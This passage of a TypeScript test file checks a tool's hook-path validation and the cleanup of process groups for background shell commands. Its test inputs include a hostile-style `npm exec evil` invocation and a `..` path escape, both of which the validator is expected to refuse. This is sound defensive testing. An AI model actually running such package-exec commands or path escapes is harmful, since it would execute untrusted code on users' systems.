  // A hook or program by its path is held to the same, without `..`, and
  // not to a package's program, which runs what it's told.
  assert.equal(hook(repo, `node ${other}/y.mjs`).problem, undefined);
  assert.match(hook(repo, `node ${other}/../other/y.mjs`).problem ?? '', /with `\.` or `\.\.` in it/);
  assert.match(hook(repo, `node ${other}/node_modules/npm/bin/npm-cli.js exec evil`).problem ?? '', /a package's program outside the repo/);
  write(shared, { tool: '#!/bin/sh\necho\n' });
  fs.chmodSync(path.join(shared, 'tool'), 0o775);
  assert.match(hook(repo, `${shared}/tool`).problem ?? '', /someone else could change/);
  // The function itself, on a system path.
  assert.equal(ownedPathProblem('/bin/sh'), undefined);
  assert.match(ownedPathProblem(path.join(root, 'nope')) ?? '', /isn't there/);
  // macOS: an access list that lets someone else write is refused whatever the mode says.
  if (process.platform === 'darwin') {
    execFileSync('/bin/chmod', ['+a', 'group:everyone allow write,append', x]);
    assert.match(asc() ?? '', /an access list there lets group:everyone write/);
    execFileSync('/bin/chmod', ['-N', x]);
    execFileSync('/bin/chmod', ['+a', 'group:everyone allow add_file,delete_child', scripts]);
    assert.match(asc() ?? '', /an access list there lets group:everyone write/);
    execFileSync('/bin/chmod', ['-N', scripts]);
    // A deny entry (macOS puts one on your home folder) is fine.
    execFileSync('/bin/chmod', ['+a', 'group:everyone deny delete', scripts]);
    assert.equal(asc(), undefined, 'deny');
    execFileSync('/bin/chmod', ['-N', scripts]);
  }
});

test("R10: a live command's `&` can't outlive it: its process group gets SIGTERM, then SIGKILL after a short grace", async () => {
  const dir = tmpDir();
  const gone = async (pid: number, ms: number) => {
    for (const end = Date.now() + ms; Date.now() < end; ) {
      try {
        process.kill(pid, 0);
      } catch {
        return true;
      }
      await new Promise((r) => setTimeout(r, 20));
    }
    return false;
  };
  const out = await runCommand('sleep 30 >/dev/null 2>&1 & echo $!', { cwd: dir, env: process.env, shell: ['/bin/sh', '-c'], killGroup: true });
  assert.equal(await gone(Number(out.text.trim()), 1000), true, 'the background sleep ended with the shell (SIGTERM)');
  // One that ignores SIGTERM gets SIGKILL once the grace is up.
  const stubborn = await runCommand("trap '' TERM; sleep 30 >/dev/null 2>&1 & echo $!", { cwd: dir, env: process.env, shell: ['/bin/sh', '-c'], killGroup: true, killGraceMs: 300 });
  const pid = Number(stubborn.text.trim());
  assert.ok(pid > 0);
  await new Promise((r) => setTimeout(r, 100));
  assert.equal(await gone(pid, 50), false, 'SIGTERM alone left it');
  assert.equal(await gone(pid, 2000), true, 'SIGKILL ended it');
  // And on a timeout: the shell itself ignoring SIGTERM, holding the output open.
  const started = Date.now();
  const timed = await runCommand("trap '' TERM; sleep 30", { cwd: dir, env: process.env, shell: ['/bin/sh', '-c'], killGroup: true, killGraceMs: 200, timeoutMs: 200 });
  assert.match(timed.text, /Stopped after/);
  assert.ok(Date.now() - started < 5000, 'SIGKILL ended it after the grace');
  // A program in a session of its own isn't reached (docs/protocol.md), but
  // its holding our output doesn't keep the command's answer waiting.
  const before = Date.now();
  const session = await runCommand(`${JSON.stringify(process.execPath)} -e "const c = require('child_process').spawn('sleep', ['30'], { detached: true, stdio: 'inherit' }); console.log(c.pid); c.unref()"`, { cwd: dir, env: process.env, shell: ['/bin/sh', '-c'], killGroup: true, killGraceMs: 200 });
  const left = Number(session.text.trim());
  assert.ok(left > 0, session.text);
  assert.ok(Date.now() - before < 5000, 'the answer came back');
  assert.equal(await gone(left, 100), false, "it's documented as not covered");
  process.kill(left, 'SIGKILL');
});
